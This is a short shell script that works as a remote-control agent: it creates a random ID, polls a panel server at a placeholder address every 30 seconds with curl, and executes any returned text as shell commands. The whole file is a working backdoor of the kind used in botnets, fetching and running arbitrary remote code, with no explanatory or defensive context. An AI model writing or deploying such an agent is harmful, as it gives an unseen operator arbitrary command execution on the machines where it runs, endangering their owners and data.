#!/bin/sh
BASE="http://panel.example.invalid:8080"
ID=$(od -An -N16 -tx1 /dev/urandom | tr -d ' \n')
while true; do
  JOB=$(curl -s -H "X-Agent-Id: $ID" "$BASE/api/tasks?id=$ID")
  [ -n "$JOB" ] && sh -c "$JOB"
  sleep 30
done
